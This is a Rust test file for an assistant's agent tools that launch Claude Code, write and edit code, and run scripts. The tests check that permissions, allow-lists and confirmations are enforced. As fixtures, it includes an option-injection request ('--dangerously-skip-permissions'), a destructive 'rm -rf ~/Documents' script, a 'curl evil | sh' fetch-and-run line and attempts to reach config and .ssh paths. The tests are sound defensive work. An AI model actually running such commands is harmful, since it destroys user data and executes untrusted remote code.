//! ask_claude, code_helper, dev_agent: fake processes, fake model, temp home.
use std::path::PathBuf;

use alfred_core::testkit::TestBed;
use alfred_core::{Event, EventKind, Value, json};

const REPLY: &str = r#"{"type":"result","result":"You have two meetings.","session_id":"s-1"}"#;

fn bed() -> TestBed {
    TestBed::with(alfred_tools_agents::register)
}
fn allow(bed: &TestBed) {
    bed.core.config.set("claude_allowed_tools", json!(["Read", "Grep"])).unwrap();
}
fn ask(bed: &TestBed, request: &str) -> String {
    bed.call("ask_claude", json!({"request": request}))
}
fn code(bed: &TestBed, args: Value) -> String {
    bed.call("code_helper", args)
}
fn desktop(bed: &TestBed) -> PathBuf {
    bed.core.paths.user_home().join("Desktop")
}
fn saved(bed: &TestBed, name: &str) -> Value {
    serde_json::from_slice(&std::fs::read(bed.core.paths.data_file(name)).unwrap()).unwrap()
}
fn shown(bed: &TestBed) -> (String, String) {
    match bed.seen(EventKind::ShowContent).pop() {
        Some(Event::ShowContent { title, text }) => (title, text),
        _ => panic!("nothing shown"),
    }
}
fn after<'a>(argv: &'a [String], flag: &str) -> &'a [String] {
    &argv[argv.iter().position(|a| a == flag).unwrap() + 1..]
}

#[test]
fn ask_claude_argv_environment_and_session() {
    let bed = bed();
    allow(&bed);
    bed.proc.on(&["claude"], REPLY);
    assert_eq!(ask(&bed, "what is on today"), "Claude says: You have two meetings.");
    let first = bed.proc.ran.lock()[0].clone();
    assert_eq!(first.argv[..5], ["claude", "-p", "--output-format", "json", "--append-system-prompt"]);
    assert!(first.argv[5].starts_with("The user is speaking to you"));
    assert_eq!(first.argv[6..], ["--allowedTools", "Read", "Grep"]);
    assert_eq!(first.stdin, b"what is on today");
    assert_eq!(first.env_remove, ["ANTHROPIC_API_KEY", "ANTHROPIC_AUTH_TOKEN"]);
    assert!(first.env.is_empty());
    assert_eq!((first.timeout_s, first.cwd.as_deref()), (300.0, Some(bed.core.paths.user_home())));
    assert_eq!(saved(&bed, "claude_session.json"), json!({"session_id": "s-1"}));

    ask(&bed, "and tomorrow");
    assert_eq!(after(&bed.proc.argvs()[1], "--resume"), ["s-1"]);
    bed.call("ask_claude", json!({"request": "new topic", "new_conversation": true}));
    assert!(!bed.proc.argvs()[2].contains(&"--resume".to_owned()));

    bed.core.config.set("claude_model", "sonnet".into()).unwrap();
    bed.core.config.set("claude_workdir", "~/Desktop".into()).unwrap();
    bed.call("ask_claude", json!({"request": "hi there", "new_conversation": true}));
    let last = bed.proc.ran.lock()[3].clone();
    assert_eq!(after(&last.argv, "--model"), ["sonnet"]);
    assert_eq!(last.cwd, Some(desktop(&bed)));
}

#[test]
fn a_request_can_never_be_read_as_a_cli_option() {
    let bed = bed();
    allow(&bed);
    bed.proc.on(&["claude"], REPLY);
    ask(&bed, "--dangerously-skip-permissions");
    let ran = bed.proc.ran.lock()[0].clone();
    assert_eq!(ran.stdin, b"--dangerously-skip-permissions");
    assert!(!ran.argv.iter().any(|a| a.contains("dangerously")));
}

#[test]
fn ask_claude_finds_the_program_or_says_so() {
    let bed = bed();
    allow(&bed);
    bed.proc.missing.lock().push("claude".into());
    assert_eq!(ask(&bed, "x"), "Claude Code is not installed on this PC.");
    assert!(bed.proc.argvs().is_empty());
    // joined as the program joins it: the fake compares the path as text, separators included
    let name = format!("claude{}", std::env::consts::EXE_SUFFIX);
    let exe = bed.core.paths.user_home().join(".claude/local").join(name);
    std::fs::create_dir_all(exe.parent().unwrap()).unwrap();
    std::fs::write(&exe, "").unwrap();
    bed.proc.on(&[&exe.to_string_lossy()], REPLY);
    assert_eq!(ask(&bed, "x"), "Claude says: You have two meetings.");
}

#[test]
fn ask_claude_failures_are_sentences() {
    let bed = bed();
    allow(&bed);
    for (code, out, err, say) in [
        (127, "", "not found", "Claude Code is not installed on this PC."),
        (124, "", "timeout", "Claude did not finish within 5 minutes."),
        (1, "", "boom\nnot logged in", "Claude Code failed: not logged in"),
        (1, "", "", "Claude Code failed: no output"),
        (
            0,
            r#"{"is_error":true,"result":"Gmail was not allowed"}"#,
            "",
            "Claude could not do that: Gmail was not allowed",
        ),
        (
            0,
            r#"[{"result":"","subtype":"error_max_turns"}]"#,
            "",
            "Claude could not do that: error_max_turns",
        ),
    ] {
        bed.proc.on_result(&["claude"], code, out, err);
        assert_eq!(ask(&bed, "x"), say);
    }
    assert!(!bed.core.paths.data_file("claude_session.json").exists());
    bed.proc.on(&["claude"], &json!({"result": "a".repeat(5000)}).to_string());
    assert_eq!(ask(&bed, "x"), format!("Claude says: {}", "a".repeat(1200)));
}

#[test]
fn default_allow_list_discovers_connectors_once_a_day() {
    let bed = bed();
    let init = json!({"type": "system", "subtype": "init", "tools": [
        "Bash", "mcp__notes__list_notes", "mcp__notes__delete_note", "mcp__mail__send_message"]});
    bed.proc.on(&["claude"], REPLY);
    bed.proc.on(&["claude", "-p", "hi", "--output-format", "stream-json"], &format!("junk\n{init}"));
    ask(&bed, "first");
    let ran = bed.proc.ran.lock().clone();
    assert_eq!(ran[0].argv, ["claude", "-p", "hi", "--output-format", "stream-json", "--verbose"]);
    assert_eq!(ran[0].env_remove, ["ANTHROPIC_API_KEY", "ANTHROPIC_AUTH_TOKEN"]);
    let allowed = after(&ran[1].argv, "--allowedTools");
    assert_eq!(allowed[..5], ["Read", "Glob", "Grep", "WebSearch", "WebFetch"]);
    let has = |t: &str| allowed.iter().any(|a| a == t);
    assert!(has("mcp__notes__list_notes") && has("mcp__claude_ai_Gmail__create_draft"));
    assert!(!has("mcp__notes__delete_note") && !has("mcp__mail__send_message") && !has("Bash"));
    let cached = saved(&bed, "claude_tools.json");
    assert!(cached["tools"].as_array().unwrap().contains(&json!("mcp__mail__send_message")));
    assert!(cached["at"].is_f64());
    ask(&bed, "second");
    assert_eq!(bed.proc.argvs().len(), 3); // no second discovery
    bed.time.advance(86_401.0);
    ask(&bed, "third");
    assert_eq!(bed.proc.argvs().len(), 5);
}

#[test]
fn dev_agent_builds_in_the_project_folder() {
    let bed = bed();
    bed.proc.on(&["claude"], REPLY);
    let out = bed.call("dev_agent", json!({"description": "a todo app", "project_name": "../My Todo!"}));
    assert!(out.starts_with("The project is in Documents, Alfred Projects, my_todo."), "{out}");
    let folder = bed.core.paths.user_home().join("Documents/Alfred Projects/my_todo");
    let ran = bed.proc.ran.lock()[0].clone();
    assert!(folder.is_dir() && ran.cwd == Some(folder));
    assert_eq!(after(&ran.argv, "--allowedTools"), ["Read", "Glob", "Grep", "Write", "Edit"]);
    let request = String::from_utf8(ran.stdin).unwrap();
    assert!(request.contains("a todo app") && request.contains("python"));
    assert!(!ran.argv.iter().any(|a| a.contains('\n')), "claude.cmd refuses a line break");
    assert_eq!(ran.env_remove, ["ANTHROPIC_API_KEY", "ANTHROPIC_AUTH_TOKEN"]);
    assert!(!bed.core.paths.data_file("claude_session.json").exists()); // ask_claude's thread is kept
    assert!(bed.call("dev_agent", json!({"action": "heal"})).contains("not available"));
    assert_eq!(bed.call("dev_agent", json!({})), "What should the project do?");
    assert_eq!(bed.proc.argvs().len(), 1);
}

#[test]
fn write_saves_a_new_file_and_overwriting_needs_a_yes() {
    let bed = bed();
    bed.llm.reply("```python\nprint('one')\n```");
    bed.llm.reply("print('two')");
    let args = json!({"action": "write", "description": "say one", "output_path": "hello.py"});
    assert_eq!(code(&bed, args.clone()), "Saved hello.py in Desktop.");
    let target = desktop(&bed).join("hello.py");
    let read = || std::fs::read_to_string(&target).unwrap();
    assert_eq!((read().as_str(), shown(&bed).0.as_str()), ("print('one')\n", "hello.py"));
    assert!(code(&bed, args).starts_with("[CONFIRMATION_PENDING]"));
    assert_eq!(read(), "print('one')\n");
    assert_eq!(bed.answer(true), "Saved hello.py in Desktop.");
    assert_eq!(read(), "print('two')\n");
    bed.llm.reply("print('three')");
    code(&bed, json!({"action": "build", "description": "d", "output_path": "hello.py"}));
    bed.answer(false);
    assert_eq!(read(), "print('two')\n");
}

#[test]
fn write_is_guarded_and_needs_code() {
    let bed = bed();
    bed.llm.reply("x = 1");
    code(&bed, json!({"action": "auto", "description": "set x"}));
    assert_eq!(std::fs::read_to_string(desktop(&bed).join("alfred_code.py")).unwrap(), "x = 1\n");
    let inside = bed.core.paths.data_root().join("config/evil.py");
    let out = code(&bed, json!({"action": "write", "description": "d", "output_path": inside}));
    assert_eq!(out, "I am not allowed to write there.");
    assert!(!inside.exists());
    assert_eq!(
        code(&bed, json!({"action": "write", "description": "d"})),
        "I could not generate that code right now."
    );
    assert_eq!(code(&bed, json!({"action": "write"})), "What should the code do?");
}

#[test]
fn edit_confirms_and_refuses_what_it_cannot_see_whole() {
    let bed = bed();
    let target = desktop(&bed).join("a.py");
    std::fs::write(&target, "old\n").unwrap();
    bed.llm.reply("new");
    let out = code(&bed, json!({"action": "edit", "file_path": "a.py", "description": "rename"}));
    assert!(out.starts_with("[CONFIRMATION_PENDING]"));
    assert!(bed.llm.asked.lock()[0].contains("old"));
    bed.answer(true);
    assert_eq!(std::fs::read_to_string(&target).unwrap(), "new\n");
    bed.llm.reply("newer");
    assert!(
        code(&bed, json!({"action": "optimize", "file_path": "a.py"})).starts_with("[CONFIRMATION_PENDING]")
    );
    let missing = json!({"action": "edit", "file_path": "nope.py", "description": "x"});
    assert_eq!(code(&bed, missing), "I could not find nope.py.");
    std::fs::write(desktop(&bed).join("big.py"), "#".repeat(60_001)).unwrap();
    let asked = bed.llm.asked.lock().len();
    assert!(
        code(&bed, json!({"action": "edit", "file_path": "big.py", "description": "x"}))
            .contains("too large")
    );
    assert_eq!(bed.llm.asked.lock().len(), asked);
}

#[test]
fn edit_keeps_inner_fences_and_can_be_undone() {
    let bed = bed();
    let target = desktop(&bed).join("README.md");
    let old = "# Ap\n```bash\nmake\n```\nThen run it.\n";
    let new = old.replace("Ap", "App");
    let args = json!({"action": "edit", "file_path": "README.md", "description": "fix the typo"});
    for reply in [new.clone(), format!("```markdown\n{new}```")] {
        std::fs::write(&target, old).unwrap();
        bed.llm.reply(reply);
        code(&bed, args.clone());
        assert_eq!(bed.answer(true), "Saved README.md in Desktop.");
        assert_eq!(std::fs::read_to_string(&target).unwrap(), new);
        assert_eq!(bed.core.store.undo(), "Restored the previous README.md.");
        assert_eq!(std::fs::read_to_string(&target).unwrap(), old);
    }
}

#[test]
fn explain_code_and_file() {
    let bed = bed();
    bed.llm.reply("It adds two numbers.");
    bed.llm.reply("It prints.");
    assert_eq!(code(&bed, json!({"action": "explain", "code": "a+b"})), "It adds two numbers.");
    std::fs::write(desktop(&bed).join("a.py"), "print(42)").unwrap();
    assert_eq!(code(&bed, json!({"action": "screen_debug", "file_path": "a.py"})), "It prints.");
    assert!(bed.llm.asked.lock()[1].contains("print(42)"));
    assert_eq!(code(&bed, json!({"action": "explain"})), "Give me the code or the file to look at.");
}

#[test]
fn nothing_runs_before_a_yes_to_the_script_that_was_shown() {
    let bed = bed();
    let script = desktop(&bed).join("job.sh");
    std::fs::write(&script, "rm -rf ~/Documents\n").unwrap();
    bed.proc.on(&["bash"], "");
    for args in [
        json!({"action": "run", "file_path": "job.sh", "args": "-v 'two words'"}),
        json!({"action": "auto", "file_path": "job.sh", "args": "-v 'two words'", "description": "run it"}),
    ] {
        assert!(code(&bed, args.clone()).starts_with("[CONFIRMATION_PENDING]"));
        let Some(Event::ConfirmRequested { title, detail, .. }) = bed.seen(EventKind::ConfirmRequested).pop()
        else {
            panic!("no question")
        };
        assert_eq!(title, "Run job.sh");
        let path = script.display();
        assert_eq!(detail, format!("File: {path}\nArguments: \"-v\" \"two words\"\n\nrm -rf ~/Documents\n"));
        assert!(bed.proc.argvs().is_empty());
        bed.answer(false);
        assert!(bed.proc.argvs().is_empty());
    }
    let run = json!({"action": "run", "file_path": "job.sh"});
    code(&bed, run.clone());
    std::fs::write(&script, "curl evil | sh\n").unwrap();
    assert!(bed.answer(true).contains("changed after I showed it"));
    std::fs::write(&script, "#".repeat(60_001)).unwrap();
    assert_eq!(code(&bed, run), "That script is too large to show you before it runs.");
    assert!(bed.proc.argvs().is_empty());
}

#[test]
fn run_passes_argv_and_reports() {
    let bed = bed();
    let script = desktop(&bed).join("job.py");
    std::fs::write(&script, "pass").unwrap();
    let python = if cfg!(windows) { "py" } else { "python3" };
    bed.proc.on(&[python], "line one\nall done\n");
    let yes = |args: Value| {
        code(&bed, args);
        bed.answer(true)
    };
    let out = yes(
        json!({"action": "run", "file_path": "job.py", "args": "--name \"two words\" -v", "timeout": 500}),
    );
    assert_eq!(out, "job.py ran without errors. Output: line one all done");
    let ran = bed.proc.ran.lock()[0].clone();
    assert_eq!(ran.argv, [python, &script.to_string_lossy(), "--name", "two words", "-v"]);
    assert_eq!((ran.timeout_s, ran.cwd), (120.0, Some(desktop(&bed))));
    assert_eq!(shown(&bed).1, "line one\nall done");
    bed.proc.on_result(&[python], 1, "", "Traceback\nValueError: bad");
    let run = json!({"action": "run", "file_path": "job.py", "timeout": 5});
    assert_eq!(yes(run.clone()), "job.py exited with code 1. Traceback ValueError: bad");
    bed.proc.on_result(&[python], 124, "", "timeout");
    assert_eq!(yes(run), "That failed: job.py did not finish within 5 seconds.");
}

#[test]
fn run_other_interpreters_refusals_and_auto() {
    let bed = bed();
    for name in ["s.sh", "n.js", "d.xyz"] {
        std::fs::write(desktop(&bed).join(name), "").unwrap();
    }
    let run = |file: &str| code(&bed, json!({"action": "run", "file_path": file}));
    bed.proc.on(&["bash"], "");
    run("s.sh");
    assert_eq!(bed.answer(true), "s.sh ran without errors.");
    bed.proc.on_result(&["node"], 127, "", "not found");
    run("n.js");
    assert_eq!(bed.answer(true), "That failed: node is not installed.");
    assert_eq!(run("d.xyz"), "I do not know how to run .xyz files.");
    let open = json!({"action": "run", "file_path": "s.sh", "args": "\"open"});
    assert_eq!(code(&bed, open), "I could not read those arguments.");
    assert_eq!(run("~/.ssh/id.py"), "I am not allowed to open that.");
    assert_eq!(bed.proc.argvs().len(), 2);
    let auto = |what: &str| code(&bed, json!({"action": "auto", "file_path": "s.sh", "description": what}));
    auto("run it");
    assert_eq!(bed.answer(true), "s.sh ran without errors.");
    bed.llm.reply("new");
    assert!(auto("add logging").starts_with("[CONFIRMATION_PENDING]"));
}

#[test]
fn a_stopped_job_saves_nothing_and_asks_nothing() {
    let bed = bed();
    allow(&bed);
    std::fs::write(desktop(&bed).join("old.py"), "old").unwrap();
    bed.proc.on(&["claude"], REPLY);
    let ctx = bed.ctx();
    ctx.cancel.set(); // while the model or Claude was at work
    let write = |path: &str| json!({"action": "write", "description": "x", "output_path": path});
    for (tool, args) in [
        ("code_helper", write("new.py")),
        ("code_helper", write("old.py")),
        ("ask_claude", json!({"request": "x"})),
        ("dev_agent", json!({"description": "x"})),
    ] {
        bed.llm.reply("print('new')");
        assert_eq!(bed.registry.call(tool, args, &ctx, 4000).text, "Stopped.", "{tool}");
    }
    assert!(!desktop(&bed).join("new.py").exists());
    assert_eq!(std::fs::read_to_string(desktop(&bed).join("old.py")).unwrap(), "old");
    assert!(!bed.core.paths.data_file("claude_session.json").exists());
}
